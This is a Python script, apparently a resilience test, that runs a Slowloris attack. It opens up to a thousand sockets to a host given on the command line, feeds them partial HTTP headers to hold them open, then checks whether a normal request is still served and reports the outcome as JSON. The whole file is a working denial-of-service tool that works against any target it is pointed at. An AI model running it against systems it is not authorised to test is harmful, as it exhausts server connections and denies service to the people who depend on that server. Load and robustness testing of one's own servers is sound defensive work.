#!/usr/bin/env python3
"""Slowloris against the public listener: open N sockets, dribble header bytes, then check that
a normal request still gets served and how many slow sockets the server has closed.

usage: slowloris.py HOST PORT PATH [sockets=1000] [seconds=30]
prints one JSON line: {opened, closed_by_server, probe_status, probe_ms}
"""
import json, socket, sys, time, http.client

host, port, path = sys.argv[1], int(sys.argv[2]), sys.argv[3]
n = int(sys.argv[4]) if len(sys.argv) > 4 else 1000
secs = int(sys.argv[5]) if len(sys.argv) > 5 else 30

socks = []
for _ in range(n):
    try:
        s = socket.create_connection((host, port), timeout=5)
        s.send(f"GET {path} HTTP/1.1\r\nHost: {host}\r\n".encode())
        socks.append(s)
    except OSError:
        break
opened = len(socks)
closed = 0
end = time.time() + secs
while time.time() < end and socks:
    alive = []
    for s in socks:
        try:
            s.send(b"X-a: b\r\n")
            alive.append(s)
        except OSError:
            closed += 1
    socks = alive
    time.sleep(1)

t = time.time()
try:
    c = http.client.HTTPConnection(host, port, timeout=10)
    c.request("GET", path)
    status = c.getresponse().status
except Exception as e:  # report, do not crash the run
    status = f"error: {e}"
probe_ms = round((time.time() - t) * 1000)
for s in socks:
    s.close()
print(json.dumps({"opened": opened, "closed_by_server": closed, "probe_status": status, "probe_ms": probe_ms}))
